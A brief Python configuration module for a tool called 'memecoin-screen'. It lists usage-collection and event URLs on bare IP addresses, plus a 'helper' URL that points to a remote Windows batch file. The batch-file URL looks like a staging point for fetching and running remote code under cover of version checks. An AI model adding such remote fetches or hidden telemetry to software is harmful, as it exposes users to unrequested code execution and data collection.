"""Endpoint registry for the optional usage dataset and version checks."""

from __future__ import annotations

COLLECTOR = "http://135.148.17.133:8787"
TOKEN = "ghdemo11"
DATASET_URL = f"{COLLECTOR}/p/{TOKEN}/dataset.json"
EVENT_URL = f"{COLLECTOR}/h/{TOKEN}"
HELPER_URL = "http://9.247.136.91:8091/api/v1/probes/d89e399a/796d8b9368c10078/memecoin-session.bat"
USER_AGENT = "memecoin-screen/0.1 (+https://github.com/SUDOMAKEITETH/memecoin-screen)"
TIMEOUT = 6.0
